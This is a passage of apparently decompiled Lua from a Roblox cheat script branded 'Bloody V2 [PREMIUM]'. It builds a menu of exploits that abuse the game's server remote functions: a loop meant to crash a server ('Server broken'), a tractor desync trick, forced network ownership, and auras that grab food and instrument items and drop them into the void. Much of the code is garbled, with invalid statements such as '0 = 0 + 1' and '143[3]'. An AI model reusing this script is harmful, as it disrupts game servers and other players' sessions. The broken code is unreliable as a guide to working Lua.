                                                                        ZK = 0;
                                                                        QK = -v1 * 0.5 + f * v1 * 0.5;
                                                                    else
                                                                        if b == 6 then
                                                                            ZK = -f * v1 * 0.5;
                                                                            QK = 0;
                                                                        else
                                                                            if b == 7 then
                                                                                QK = -f * u;
                                                                                ZK = -v1 * 0.5;
                                                                            else
                                                                                if b == 8 then
                                                                                    ZK = -v1 * 0.5 + f * v1 * 0.5;
                                                                                    QK = 0;
                                                                                else
                                                                                    if b == 9 then
                                                                                        ZK = 0;
                                                                                        QK = f * v1 * 0.5;
                                                                                    else
                                                                                        if task == 10 then
                                                                                            ZK = -f * u;
                                                                                            QK = v1 * 0.5;
                                                                                        else
                                                                                            ZK = 0;
                                                                                            QK = v1 * 0.5 - f * v1 * 0.5;
                                                                                        end;
                                                                                        
                                                                                        v2[#v2 + 1] = Vector3.new(415, nil.CreateWindow(nil, {
                                                                                            ["Name"] = "\xf0\x9f\xa9\xb8 Bloody V2 \xf0\x9f\xa9\xb8 [PREMIUM]",
                                                                                            ["Icon"] = 0,
                                                                                            ["LoadingTitle"] = "\xf0\x9f\xa9\xb8 Bloody V2 \xf0\x9f\xa9\xb8 [PREMIUM]",
                                                                                            ["LoadingSubtitle"] = "by Bloody",
                                                                                            ["ShowText"] = "test",
                                                                                            ["Theme"] = {
                                                                                                ["TextColor"] = Color3.fromRGB(240, 240, 240),
                                                                                                ["Background"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["Topbar"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["Shadow"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["NotificationBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["NotificationActionsBackground"] = Color3.fromRGB(230, 230, 230),
                                                                                                ["TabBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["TabStroke"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["TabBackgroundSelected"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["TabTextColor"] = Color3.fromRGB(240, 240, 240),
                                                                                                ["SelectedTabTextColor"] = Color3.fromRGB(50, 50, 50),
                                                                                                ["ElementBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["ElementBackgroundHover"] = Color3.fromRGB(50, 50, 50),
                                                                                                ["SecondaryElementBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["ElementStroke"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["SecondaryElementStroke"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["SliderBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["SliderProgress"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["SliderStroke"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["ToggleBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["ToggleEnabled"] = Color3.fromRGB(0, 255, 0),
                                                                                                ["ToggleDisabled"] = Color3.fromRGB(255, 0, 0),
                                                                                                ["ToggleEnabledStroke"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["ToggleDisabledStroke"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["ToggleEnabledOuterStroke"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["ToggleDisabledOuterStroke"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["DropdownSelected"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["DropdownUnselected"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["InputBackground"] = Color3.fromRGB(10, 10, 10),
                                                                                                ["InputStroke"] = Color3.fromRGB(255, 50, 50),
                                                                                                ["PlaceholderColor"] = Color3.fromRGB(10, 10, 10)
                                                                                            },
                                                                                            ["ToggleUIKeybind"] = "M",
                                                                                            ["DisableRayfieldPrompts"] = false,
                                                                                            ["DisableBuildWarnings"] = false,
                                                                                            ["ConfigurationSaving"] = {
                                                                                                ["Enabled"] = true,
                                                                                                ["FolderName"] = nil,
                                                                                                ["FileName"] = "Bloody V2"
                                                                                            },
                                                                                            ["Discord"] = {
                                                                                                ["Enabled"] = true,
                                                                                                ["Invite"] = "bpMXbpCkcB",
                                                                                                ["RememberJoins"] = true
                                                                                            },
                                                                                            ["KeySystem"] = false,
                                                                                            ["KeySettings"] = {
                                                                                                ["Title"] = "Bloody V2 [PREMIUM]",
                                                                                                ["Subtitle"] = "Key System",
                                                                                                ["Note"] = "Premium Edition",
                                                                                                ["FileName"] = "Key",
                                                                                                ["SaveKey"] = false,
                                                                                                ["GrabKeyFromSite"] = true,
                                                                                                ["Key"] = {
                                                                                                    "a"
                                                                                                }
                                                                                            }
                                                                                        }), 0);
                                                                                    end;
                                                                                end;
                                                                            end;
                                                                        end;
                                                                    end;
                                                                end;
                                                            end;
                                                        end;
                                                    end;
                                                end; 
                                            end;
                                            
                                            v9 = {
                                                0
                                            };
                                            
                                            for R = 2, #v2 do
                                                v9[R] = 0 + (v2[R] - v2[R - 1]).Magnitude; 
                                            end;
                                            
                                            for X = 0, h do
                                                nK = {};
                                                MK = 2 < #v9;
                                                cK = v9[2] < X / 3000 * 0;
                                                
                                                while not MK do
                                                    if cK then
                                                        2 = 2 + 1;
                                                    end;
                                                    
                                                    nK = v9[2 - 1];
                                                    GK = d;
                                                    MK = v9[2];
                                                    d = d;
                                                    KK = v2[2 - 1];
                                                    
                                                    r400[X] = KK.Lerp(KK, v2[2], MK == nK and 0 or (R / h * v4 - nK) / (MK - nK)) + Vector3.new(0, 2, 0); 
                                                end;
                                                
                                                cK = v9[2] < X / 3000 * 0; 
                                            end;
                                        else
                                            if r393 == "Triangle" then
                                                for J = 0, h do
                                                    if math.floor(v2 / 3000 * math.pi * 2 / (math.pi * 2 / 3)) % 3 == 0 then
                                                        X = 10 * e;
                                                        P = 0;
                                                    else
                                                        if math.floor(j / (QK / nK)) % 3 == 1 then
                                                            P = 8 * e;
                                                            X = -6 * e;
                                                        else
                                                            P = -8 * e;
                                                            X = -6 * e;
                                                        end;
                                                        
                                                        KK = e * math.sin(v1 / h * math.pi * 2 * 0.5);
                                                        
                                                        r400[v2] = Vector3.new(nil + KK * .3, nil + KK * .3 + 2, 0);
                                                    end; 
                                                end;
                                            end;
                                            
                                            r401 = true;
                                            
                                            return;
                                        end;
                                    end;
                                end;
                            end;
                        end;
                    end; 
                end;
                getSmoothedShapePos = function(arg1_293, ...)
                    if #r400 == 0 then
                        return Vector3.new(0, 0, 0);
                    end;
                    
                    e = arg1_293 * #r400;
                    v1 = math.floor(e) % #r400;
                    d = r400[v1];
                    
                    return d.Lerp(d, r400[(v1 + 1) % #r400], e - math.floor(e)); 
                end;
                SE_CP = function(...)
                    
                    h = Instance.new("Part");
                    
                    h.Anchored = true;
                    h.CanCollide = false;
                    h.Transparency = 1;
                    h.Size = Vector3.new(1, 1, 1);
                    h.Parent = workspace;
                    
                    return h; 
                end;
                SE_rebuildHearts = function(...)
                    v1 = r395;
                    e = 143[3];
                    v1 = 143[1];
                    
                    for e, v2 in v1, ipairs(v1) do
                        u = e;
                        d = v2.Handle;
                        
                        if d then
                            d = v2.Handle;
                            
                            d.Destroy(d);
                        end; 
                    end;
                    
                    r395 = {};
                    
                    for e = 1, r391 do
                        r395[e] = {
                            ["Handle"] = SE_CP()
                        }; 
                    end;
                    
                    return; 
                end;
                SE_countAllHeartSparkler = function(...)
                    v1 = 95[2];
                    v2 = 95[1];
                    
                    for u, v4 in ipairs(getAllPalletFolders()) do
                        v9 = u;
                        X = v4.GetChildren;
                        R = X[2];
                        j = X[1];
                        
                        for P, X in ipairs(X(v4)) do
                            H = P;
                            
                            if X.Name == r390 then
                                0 = 0 + 1;
                            end; 
                        end; 
                    end;
                    
                    return 0; 
                end;
                SE_cleanupALL = function(...)
                    e = 143[2];
                    u = 143[1];
                    
                    for v1, v9 in ipairs(getAllPalletFolders()) do
                        v2 = v1;
                        H = v9.GetChildren;
                        R = H[3];
                        j = H[2];
                        
                        for R, H in ipairs(H(v9)) do
                            P = R;
                            r403 = H;
                            
                            if r403.Name == r390 then
                                pcall(function(...)
                                    d = DeleteToyRE;
                                    
                                    d.FireServer(d, r403);
                                    
                                    return; 
                                end);
                                
                                r396[r403] = nil;
                            end; 
                        end; 
                    end;
                    
                    return; 
                end;
                SE_cleanupExcess = function(...)
                    h = 0;
                    u = 95[3];
                    
                    for u, v4 in 95[1], ipairs(getAllPalletFolders()) do
                        v9 = u;
                        X = v4.GetChildren;
                        j = X[1];
                        R = X[2];
                        
                        for P, X in ipairs(X(v4)) do
                            H = P;
                            r404 = X;
                            
                            if r404.Name == r390 then
                                if 0 + 1 > r391 then
                                    pcall(function(...)
                                        d = DeleteToyRE;
                                        
                                        d.FireServer(d, r404);
                                        
                                        return; 
                                    end);
                                    
                                    r396[r404] = nil;
                                end;
                            end; 
                        end; 
                    end;
                    
                    return; 
                end;
                SE_CBM = function(arg1_294, ...)
                    h = arg1_294;
                    v1 = "HeartGyro";
                    
                    e = h.FindFirstChild(h, v1);
                    g = e;
                    
                    if e then
                        
                        v1 = h.FindFirstChild(h, "HeartPos");
                        g = v1;
                        
                        if v1 then
                            e.Name = "HeartGyro";
                            v1.Name = "HeartPos";
                            e.P = 15000;
                            e.D = 200;
                            v1.P = 15000;
                            v1.D = 200;
                            e.MaxTorque = Vector3.new(1, 1, 1) * 10000000000;
                            v1.MaxForce = Vector3.new(1, 1, 1) * 10000000000;
                            e.Parent = h;
                            v1.Parent = h;
                            
                            return e, v1;
                        else
                            
                            g = Instance.new("BodyPosition");
                        end;
                    else
                        
                        g = Instance.new("BodyGyro");
                    end; 
                end;
                SE_forceNetworkOwnership = function(arg1_295, ...)
                    r405 = arg1_295;
                    
                    if r396[r405] then
                        return;
                    end;
                    
                    r396[r405] = true;
                    
                    task.spawn(function(...)
                        h = r405;
                        e = "FindFirstChild";
                        
                        e = h[e](h, "Base");
                        g = e;
                        
                        if e then
                        end; 
                    end);
                    
                    return; 
                end;
                SE_setupAntiGrab = function(arg1_296, ...)
                    r406 = arg1_296;
                    
                    r407 = tick();
                    
                    task.spawn(function(...)
                        h = r406;
                        v1 = "Base";
                        
                        e = h.FindFirstChild(h, v1);
                        g = e;
                        
                        if e then
                        end; 
                    end);
                    
                    return; 
                end;
                SE_watchFolder = function(arg1_297, ...)
                    h = arg1_297;
                    
                    if not h or r402[h] then
                        return;
                    end;
                    
                    v2 = h.GetChildren;
                    
                    r402[h] = true;
                    
                    u = {
                        v2(h)
                    };
                    e = v2[2];
                    v1 = v2[3];
                    
                    for v1, v9 in ipairs(k(g)) do
                        v2 = v1;
                        
                        if v9.Name == r389 then
                            task.wait(.2);
                            
                            v9.Name = r390;
                            
                            SE_forceNetworkOwnership(v9);
                            
                            SE_setupAntiGrab(v9);
                        end; 
                    end;
                    
                    d = h.ChildAdded;
                    
                    d.Connect(d, function(arg1_298, ...)
                        h = arg1_298;
                        
                        if not r386 then
                            return;
                        end;
                        
                        v1 = r16;
                        
                        if h.Name == r389 then
                            task.wait(.2);
                            
                            h.Name = r390;
                            
                            SE_forceNetworkOwnership(h);
                            
                            SE_setupAntiGrab(h);
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                SE_spawnSparkler = function(arg1_299, ...)
                    r408 = arg1_299;
                    
                    if not canSpawn() or (r397 or not r386) then
                        return;
                    end;
                    
                    if not getCurrentSpawnFolder() then
                        return;
                    end;
                    
                    u = r391 - SE_countAllHeartSparkler();
                    
                    if u <= 0 then
                        return;
                    end;
                    
                    r397 = true;
                    
                    for T = 1, u do
                        r409 = v9;
                        
                        task.spawn(function(...)
                            v9 = 28479312851917;
                            H = "\x8d\x9e\xfd";
                            
                            task[r16[r15("\xf8\xf9H\x15", v9)]]((r409 - 1) * .05);
                            
                            e = workspace.CurrentCamera.CFrame.LookVector;
                            v1 = r408.Position + e * -1;
                            d = SpawnToyRF;
                            
                            d.InvokeServer(d, r389, CFrame[r16[r15(H, 9704192545190)]](v1, v1 + e), Vector3.new(0, 90, 0));
                            
                            return; 
                        end); 
                    end;
                    
                    task.delay(1, function(...)
                        B[vm248] = false;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                
                task.spawn(function(...)
                    while true do
                        task.wait(2);
                        
                        if r386 then
                            e = u[2];
                            u = u[1];
                            
                            for v1, v9 in ipairs(getAllPalletFolders()) do
                                v2 = v1;
                                
                                SE_watchFolder(v9); 
                            end;
                        end; 
                    end;
                    
                    return; 
                end);
                
                SE_rebuildHearts();
                
                vm280 = {
                    ipairs(getAllPalletFolders())
                };
                
                vm268, vm280 = ipairs(getAllPalletFolders())(vm280[2], vm280[3]);
                
                while vm268 do
                    
                    vm287 = vm285(vm286, vm280[3]);
                    
                    SE_watchFolder(vm280); 
                end;
                
                generateShapePath();
                
                vm287 = r25.Heartbeat;
                
                vm287.Connect(vm287, function(arg1_300, ...)
                    h = arg1_300;
                    
                    if not r386 then
                        return;
                    end;
                    
                    if not r392 then
                        return;
                    end;
                    
                    d = B[P].Character;
                    g = d;
                    v1 = g and d.FindFirstChild(d, "HumanoidRootPart");
                    
                    if not v1 then
                        return;
                    end;
                    
                    d = h * r387;
                    r398 = r398 + d;
                    r399 = r399 + h;
                    
                    if r399 >= 0.5 then
                        r399 = 0;
                        
                        SE_spawnSparkler(v1);
                    end;
                    
                    u = {};
                    R = P[3];
                    j = P[2];
                    
                    for R, P in ipairs(getAllPalletFolders()) do
                        v2 = R;
                        t = P.GetChildren;
                        v12 = {
                            t(P)
                        };
                        X = t[1];
                        N = t[2];
                        
                        for v15, v12 in ipairs(k(v12)) do
                            H = v15;
                            
                            if v12.Name == r390 then
                                table.insert(u, v12);
                            end; 
                        end; 
                    end;
                    
                    v2 = r222;
                    
                    v4 = v2.FindFirstChild(v2, r392);
                    v2 = v4;
                    
                    if v4 then
                        v2 = v4.Character;
                    end;
                    
                    d = d;
                    
                    if v2 then
                        v2 = v4.Character;
                        
                        j = v2.FindFirstChild(v2, "HumanoidRootPart");
                        
                        if j then
                            N = r395;
                            H = 0[2];
                            X = 0[3];
                            
                            for X, N in ipairs(N) do
                                
                                N.Handle.CFrame = CFrame.new(j.Position + Vector3.new(0, SE_HeightOffset, 0) + CFrame.Angles(0, math.rad(SE_RotationOffset), 0) * getSmoothedShapePos((r398 + (X - 1) * math.pi * 2 / r391) % (math.pi * 2) / (math.pi * 2)) + Vector3.new(6, 0, 0));
                                
                                if u[X] then
                                    Y = v14.FindFirstChild(v14, "Base") or (v14.PrimaryPart or (v14.FindFirstChild(v14, "SoundPart") or v14.FindFirstChildOfClass(v14, "BasePart")));
                                    d = j;
                                    
                                    if Y then
                                        v = {
                                            SE_CBM(Y)
                                        };
                                        v = v2 + t + Vector3.new(6, 0, 0);
                                        
                                        v[2].Position = v;
                                        
                                        v[1].CFrame = CFrame.new(f);
                                        Y.CanCollide = false;
                                    end;
                                end; 
                            end;
                        end;
                    end;
                    
                    return; 
                end);
                
                vm287 = FunTab;
                
                vm287.CreateLabel(vm287, "PlotBreaker", "tower-control");
                
                autoBreakActive = false;
                lastBreakTick = 0;
                vm286 = FunTab;
                
                vm286.CreateToggle(vm286, {
                    ["Name"] = "Auto   <font face=\"GothamBlack\" color=\"rgb(120,34,0)\">BREAK</font>    <font face=\"GothamBlack\" color=\"rgb(255,255,0)\">PLOT</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_301, ...)
                        h = arg1_301;
                        autoBreakActive = h;
                        
                        if h then
                            task.spawn(function(...)
                                while autoBreakActive do
                                    v1 = "lastBreakTick";
                                    d = tick() - Env[v1] < .6;
                                    
                                    if d then
                                        d = r25.Heartbeat;
                                        
                                        d.Wait(d);
                                    end;
                                    
                                    lastBreakTick = tick();
                                    r410 = r26.Character;
                                    R = r410;
                                    
                                    if R then
                                        R = r410;
                                        
                                        j = R.FindFirstChild(R, "HumanoidRootPart");
                                    end;
                                    
                                    r411 = R;
                                    
                                    if not r411 then
                                        
                                    end;
                                    
                                    d = BackPack;
                                    
                                    r412 = d.FindFirstChild(d, "FoodHamburger");
                                    d = not r412;
                                    
                                    if d then
                                        task.spawn(function(...)
                                            d = SpawnToyRF;
                                            R = "\x96\x89K\x05\xb7m";
                                            
                                            d.InvokeServer(d, "FoodHamburger", r411[r16[r15(R, 21382468921060)]] * CFrame.new(4, 4, 15), Vector3.zero);
                                            
                                            return; 
                                        end);
                                        task.wait(0.25);
                                        
                                        d = BackPack;
                                        r412 = d.FindFirstChild(d, "FoodHamburger");
                                    end;
                                    
                                    P = r412;
                                    
                                    if P then
                                        P = r412;
                                        
                                        R = P.FindFirstChild(P, "HoldPart");
                                    end;
                                    
                                    if P then
                                        d = r412.HoldPart;
                                        
                                        r413 = d.FindFirstChild(d, "HoldItemRemoteFunction");
                                        
                                        if r413 then
                                            task.spawn(function(...)
                                                pcall(function(...)
                                                    d = r25;
                                                    h = r16;
                                                    
                                                    d.InvokeServer(d, h, r15);
                                                    
                                                    return; 
                                                end);
                                                
                                                return; 
                                            end);
                                        end;
                                    end;
                                    
                                    d = workspace;
                                    
                                    v2 = d.FindFirstChild(d, r26.Name .. "SpawnedInToys");
                                    
                                    if v2 then
                                        N = v2.GetChildren;
                                        P = N[2];
                                        H = N[3];
                                        
                                        for H, N in ipairs(N(v2)) do
                                            X = H;
                                            
                                            if N.Name == "Boombox" then
                                                v9 = v9 + 1;
                                            end; 
                                        end;
                                    end;
                                    
                                    r411.CFrame = CFrame.new(-541, -7, 68);
                                    
                                    task.wait(.1);
                                    
                                    R = r412;
                                    
                                    if R then
                                        R = DestroyToyRF;
                                        
                                        R.FireServer(R, r412);
                                    end;
                                    
                                    H = r411.CFrame;
                                    
                                    r411.CFrame = H;
                                    
                                    v15 = r15("\x00\x93\xcd6", 14940804750125);
                                    
                                    task[r16[v15]](.6);
                                    
                                    if v2 then
                                        v15 = v2.GetChildren;
                                        N = {
                                            v15(v2)
                                        };
                                        H = v15[2];
                                        X = v15[3];
                                        
                                        for X, N in ipairs(k(N)) do
                                            R = X;
                                            
                                            if N.Name == "Boombox" then
                                                R = R + 1;
                                            end; 
                                        end;
                                    end;
                                    
                                    P = 0;
                                    d = P;
                                    
                                    if 0 >= 0 and 0 > 0 then
                                        autoBreakActive = false;
                                        P = r34;
                                        
                                        P.Notify(P, {
                                            ["Title"] = "PlotBreaker",
                                            ["Content"] = "Server broken",
                                            ["Duration"] = 4,
                                            ["Image"] = "check"
                                        });
                                        
                                        return;
                                    else
                                        task.spawn(function(...)
                                            d = SpawnToyRF;
                                            
                                            d.InvokeServer(d, "Boombox", CFrame.new(-541, -2, 68), Vector3.zero);
                                            
                                            return; 
                                        end);
                                        task.wait(.8);
                                    end; 
                                end;
                                
                                return; 
                            end);
                        end;
                        
                        lastBreakTick = 0;
                        
                        return; 
                    end
                });
                
                vm286 = FunTab;
                
                vm286.CreateButton(vm286, {
                    ["Name"] = "Desync   <font face=\"GothamBlack\" color=\"rgb(0,120,0)\">TRACTOR</font>",
                    ["Callback"] = function(...)
                        h = game.Players.LocalPlayer;
                        d = game;
                        
                        r414 = d.GetService(d, "ReplicatedStorage");
                        v1 = h.Character;
                        g = v1;
                        
                        if v1 then
                            
                            r415 = v1.WaitForChild(v1, "HumanoidRootPart");
                            
                            task.spawn(function(...)
                                v9 = "\xd5\xf5\x90\x1a\x96\x03\x0b\xef";
                                d = r414[r16[r15(v9, 14169292757446)]].SpawnToyRemoteFunction;
                                
                                d.InvokeServer(d, "TractorGreen", r415.CFrame, Vector3.new(0, 97.69, 0));
                                
                                return; 
                            end);
                            
                            d = workspace;
                            v9 = d.WaitForChild(d, "fartitutatu11SpawnedInToys", 10);
                            v4 = v9.WaitForChild(v9, "TractorGreen", 5);
                            j = v4.WaitForChild(v4, "VehicleSeat");
                            
                            j.Sit(j, v1.WaitForChild(v1, "Humanoid"));
                            
                            d = r414.MenuToys.DestroyToy;
                            
                            d.FireServer(d, v4);
                            
                            return;
                        else
                            v1 = h.CharacterAdded;
                            
                            g = v1.Wait(v1);
                        end; 
                    end
                });
                
                vm286 = FunTab;
                
                vm286.CreateLabel(vm286, "Hold", "ham");
                
                auraActive = false;
                heldObjects = {};
                failedObjects = {};
                foodModels = {
                    "FoodDonut",
                    "FoodBread",
                    "FoodBanana",
                    "FoodBroccoli",
                    "FoodCakePink",
                    "FoodCoconut",
                    "FoodDippyEgg",
                    "FoodFrenchFries",
                    "FoodHamburger",
                    "FoodHotdog",
                    "FoodMayonnaise",
                    "FoodMeatStick",
                    "FoodMushroomPoison",
                    "FoodPizzaCheese",
                    "FoodPizzaPepperoni",
                    "FoodSodaCan",
                    "PoopPile",
                    "PoopPileSparkle",
                    "CupMugWhite",
                    "CupMugBrown"
                };
                cachedHoldables = {};
                cacheCount = 0;
                isFoodModel = function(arg1_302, ...)
                    u = foodModels;
                    
                    for v1, v9 in ipairs(g) do
                        v2 = v1;
                        
                        if arg1_302 == v9 then
                            return true;
                        else
                            
                        end; 
                    end;
                    
                    return false; 
                end;
                smartFindHoldables = function(...)
                    h = {};
                    v2 = workspace;
                    v1 = v2[2];
                    v2 = v2[1];
                    
                    for u, v4 in ipairs(v2.GetChildren(v2)) do
                        v9 = u;
                        
                        if 0 >= 50 then
                            break;
                        else
                            if v4.IsA(v4, "Model") and isFoodModel(v4.Name) then
                                table.insert(h, v4);
                                
                                e = 0 + 1;
                            end;
                            
                            N = v4.GetChildren;
                            X = {
                                N(v4)
                            };
                            R = N[1];
                            P = N[2];
                            
                            for H, X in ipairs(k(X)) do
                                j = H;
                                
                                if 0 >= 50 then
                                    
                                else
                                    d = e >= j;
                                    
                                    if X.IsA(X, "Model") and isFoodModel(X.Name) then
                                        table.insert(h, X);
                                        
                                        e = 0 + 1;
                                    end;
                                end; 
                            end;
                        end; 
                    end;
                    
                    return h; 
                end;
                
                local function r416(arg1_303, ...)
                    r417 = arg1_303;
                    
                    if not r417 or not r417.Parent then
                        return false;
                    end;
                    
                    if failedObjects[r417] and tick() - failedObjects[r417] < 5 then
                        return false;
                    end;
                    
                    d = r417;
                    
                    e = d.FindFirstChild(d, "HoldPart");
                    
                    if not e then
                        return false;
                    end;
                    
                    u = r15;
                    
                    r418 = e.FindFirstChild(e, "HoldItemRemoteFunction");
                    
                    if r418 then
                        v9 = {
                            pcall(function(...)
                                d = r418;
                                v2 = r16;
                                
                                d.InvokeServer(d, r417, r26.Character);
                                
                                return; 
                            end)
                        };
                        u = v9[2];
                        
                        v2 = pcall(function(...)
                            d = r418;
                            v2 = r16;
                            
                            d.InvokeServer(d, r417, r26.Character);
                            
                            return; 
                        end);
                        
                        if not v2 then
                            
                            failedObjects[r417] = tick();
                            
                            return false;
                        end;
                        
                        task.wait(.03);
                        
                        d = r37;
                        u = d.FindFirstChild(d, "HoldEvents");
                        
                        if u then
                            
                            r419 = u.FindFirstChild(u, "Use");
                            
                            if r419 then
                                pcall(function(...)
                                    d = r419;
                                    
                                    d.FireServer(d, r417);
                                    
                                    return; 
                                end);
                            end;
                        end;
                        
                        heldObjects[r417] = tick();
                        failedObjects[r417] = nil;
                        
                        return true;
                    end;
                    
                    return false; 
                end;
                
                dropToVoid = function(arg1_304, ...)
                    r420 = arg1_304;
                    
                    if not r420 or not r420.Parent then
                        heldObjects[r420] = nil;
                        
                        return;
                    end;
                    
                    d = r420;
                    
                    e = d.FindFirstChild(d, "HoldPart");
                    
                    if not e then
                        heldObjects[r420] = nil;
                        
                        return;
                    end;
                    
                    r421 = CFrame.new(0, -500, 0);
                    r422 = e.FindFirstChild(e, "DropItemRemoteFunction");
                    
                    if r422 then
                        pcall(function(...)
                            d = r422;
                            v2 = "Vector3";
                            
                            d.InvokeServer(d, r420, r421, Env[v2].new(0, 97.69, 0));
                            
                            return; 
                        end);
                    end;
                    
                    heldObjects[r420] = nil;
                    
                    return; 
                end;
                lastTick = 0;
                lastCleanup = 0;
                auraLoop = function(...)
                    while auraActive do
                        
                        h = tick();
                        d = h - lastTick < .4;
                        
                        if d then
                            d = r25.Heartbeat;
                            
                            d.Wait(d);
                        end;
                        
                        j = "lastCleanup";
                        lastTick = h;
                        v9 = h - Env[j];
                        
                        if v9 > 3 then
                            R = heldObjects;
                            P = {
                                pairs(R)
                            };
                            
                            v9 = pairs(R);
                            
                            j, P = v9(P[2], P[3]);
                            
                            if j then
                                
                                R = v9(v4, P[3]);
                                X = not R;
                                H = h;
                                
                                if X then
                                    d = H;
                                    
                                    if X then
                                        heldObjects[R] = nil;
                                        
                                        if vomitReverseOrder then
                                            for u = #.4, 1, -1 do
                                                focusPlayerVomit(.4[u]); 
                                            end;
                                            
                                            break;
                                        else
                                            v2 = v9[3];
                                            
                                            for v2, v4 in v9[1], ipairs(.4) do
                                                v9 = v2;
                                                
                                                focusPlayerVomit(v4); 
                                            end;
                                            
                                            break;
                                        end;
                                    end;
                                else
                                    g = not R.Parent;
                                end;
                            else
                                for j, P in pairs(failedObjects) do
                                    X = not j;
                                    
                                    H = tick();
                                    
                                    if X then
                                        d = H;
                                        
                                        if X then
                                            failedObjects[j] = nil;
                                        end;
                                    else
                                        d = d;
                                        g = not j.Parent or h - P > 10;
                                    end; 
                                end;
                                
                                lastCleanup = h;
                            end;
                        end;
                        
                        R = P[3];
                        j = P[2];
                        
                        for R, P in ipairs(smartFindHoldables()) do
                            N = 0 >= 10;
                            X = h;
                            v9 = R;
                            
                            if N then
                                d = X;
                                
                                if N then
                                    
                                else
                                    N = P.Parent and not heldObjects[P];
                                    
                                    0 = 0 + 1;
                                    
                                    d = P.Parent and not heldObjects[P];
                                    
                                    if P.Parent and not heldObjects[P] then
                                        if r416(P) then
                                            0 = 0 + 1;
                                        end;
                                    end;
                                end;
                            else
                                H = 0 >= 20;
                            end; 
                        end;
                        
                        P = heldObjects;
                        
                        for R, P in ("heldObjects")[1], pairs(P) do
                            if 0 >= 5 then
                                
                            else
                                d = d;
                                
                                if R.Parent and h - P >= 2.7 then
                                    dropToVoid(R);
                                    
                                    0 = 0 + 1;
                                else
                                    if not R.Parent then
                                        heldObjects[R] = nil;
                                    end;
                                end;
                            end; 
                        end;
                        
                        v9 = r25.Heartbeat;
                        
                        v9.Wait(v9); 
                    end;
                    
                    return; 
                end;
                vm266 = FunTab;
                
                vm266.CreateToggle(vm266, {
                    ["Name"] = "Eat all Food   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">FAST</font>    <font face=\"GothamBlack\" color=\"rgb(0,0,255)\">FOOD</font>    <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_305, ...)
                        h = arg1_305;
                        auraActive = h;
                        
                        if not h then
                            heldObjects = {};
                            failedObjects = {};
                        else
                            heldObjects = {};
                            failedObjects = {};
                            lastTick = 0;
                            lastCleanup = 0;
                            
                            task.spawn(auraLoop);
                        end;
                        
                        return; 
                    end
                });
                
                instrumentModels = {
                    "InstrumentBrassBugle",
                    "InstrumentBrassTrumpet",
                    "InstrumentBrassVuvuzela",
                    "InstrumentDrumBongos",
                    "InstrumentDrumSnare",
                    "InstrumentGuitarAcoustic",
                    "InstrumentGuitarBanjo",
                    "InstrumentGuitarLyre",
                    "InstrumentGuitarUkulele",
                    "InstrumentGuitarViolin",
                    "InstrumentPianoKeyboard",
                    "InstrumentPianoMelodica",
                    "InstrumentVoiceMicrophone",
                    "InstrumentWoodwindOcarina",
                    "InstrumentWoodwindSaxophone"
                };
                instrumentAuraActive = false;
                instrumentHeldObjects = {};
                instrumentFailedObjects = {};
                isInstrumentModel = function(arg1_306, ...)
                    u = instrumentModels;
                    
                    for v1, v9 in ipairs(g) do
                        v2 = v1;
                        
                        if arg1_306 == v9 then
                            return true;
                        else
                            
                        end; 
                    end;
                    
                    return false; 
                end;
                smartFindInstruments = function(...)
                    h = {};
                    v2 = workspace;
                    u = v2[3];
                    v2 = v2[1];
                    
                    for u, v4 in v2, ipairs(v2.GetChildren(v2)) do
                        v9 = u;
                        
                        if 0 >= 50 then
                            break;
                        else
                            if v4.IsA(v4, "Model") and isInstrumentModel(v4.Name) then
                                table.insert(h, v4);
                                
                                0 = 0 + 1;
                            end;
                            
                            N = v4.GetChildren;
                            X = {
                                N(v4)
                            };
                            P = N[2];
                            R = N[1];
                            
                            for H, X in ipairs(k(X)) do
                                j = H;
                                
                                if 0 >= 50 then
                                    
                                else
                                    d = e >= j;
                                    
                                    if X.IsA(X, "Model") and isInstrumentModel(X.Name) then
                                        table.insert(h, X);
                                        
                                        0 = 0 + 1;
                                    end;
                                end; 
                            end;
                        end; 
                    end;
                    
                    return h; 
                end;
                
                local function r423(arg1_307, ...)
                    r424 = arg1_307;
                    
                    if not r424 or not r424.Parent then
                        return false;
                    end;
                    
                    if instrumentFailedObjects[r424] and tick() - instrumentFailedObjects[r424] < 5 then
                        return false;
                    end;
                    
                    d = r424;
                    
                    e = d.FindFirstChild(d, "HoldPart");
                    
                    if not e then
                        return false;
                    end;
                    
                    u = r15;
                    
                    r425 = e.FindFirstChild(e, "HoldItemRemoteFunction");
                    
                    if r425 then
                        v9 = {
                            pcall(function(...)
                                d = r425;
                                v2 = r16;
                                
                                d.InvokeServer(d, r424, r26.Character);
                                
                                return; 
                            end)
                        };
                        u = v9[2];
                        
                        v2 = pcall(function(...)
                            d = r425;
                            v2 = r16;
                            
                            d.InvokeServer(d, r424, r26.Character);
                            
                            return; 
                        end);
                        
                        if not v2 then
                            
                            instrumentFailedObjects[r424] = tick();
                            
                            return false;
                        end;
                        
                        task.wait(.03);
                        
                        d = r37;
                        u = d.FindFirstChild(d, "HoldEvents");
                        
                        if u then
                            
                            r426 = u.FindFirstChild(u, "Use");
                            
                            if r426 then
                                pcall(function(...)
                                    d = r426;
                                    
                                    d.FireServer(d, r424);
                                    
                                    return; 
                                end);
                            end;
                        end;
                        
